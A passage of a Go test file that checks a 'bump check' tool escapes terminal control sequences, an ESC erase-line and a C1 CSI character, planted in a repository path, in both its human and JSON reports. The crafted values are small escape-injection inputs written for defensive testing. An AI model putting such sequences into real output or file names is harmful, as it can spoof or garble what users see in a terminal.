	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	res := runBumpCheck(t, dir)
	if strings.Contains(res.stdout, "\x1b") {
		t.Errorf("the human report carries a raw escape:\n%q", res.stdout)
	}
	if !strings.Contains(res.stdout, "\\x1b[2K") {
		t.Errorf("the escape is not shown escaped:\n%q", res.stdout)
	}
}

func TestBumpCheckJSONEscapesC1ControlsFromACandidate(t *testing.T) {
	missing := "file://" + filepath.Join(t.TempDir(), "never\u009b2K.git")
	r := fooRemote(t)
	r.release(2, "v1.1.0", map[string]string{"stacks/s.yaml": "extends:\n  - \"" + missing + "/stacks/s.yaml@v1.0.0\"\n" + bumpFooStack})
	dir := bumpConsumer(t, []string{r.stackRef("v1.0.0")}, "", map[string]string{}, r.row())

	res := runBumpCheck(t, dir, "--json")
	if strings.ContainsRune(res.stdout, '\u009b') {
		t.Errorf("the JSON report carries a raw C1 control:\n%q", res.stdout)
	}
	if !strings.Contains(res.stdout, `\u009b`) {
		t.Errorf("the control is not written as an escape:\n%q", res.stdout)
	}
}
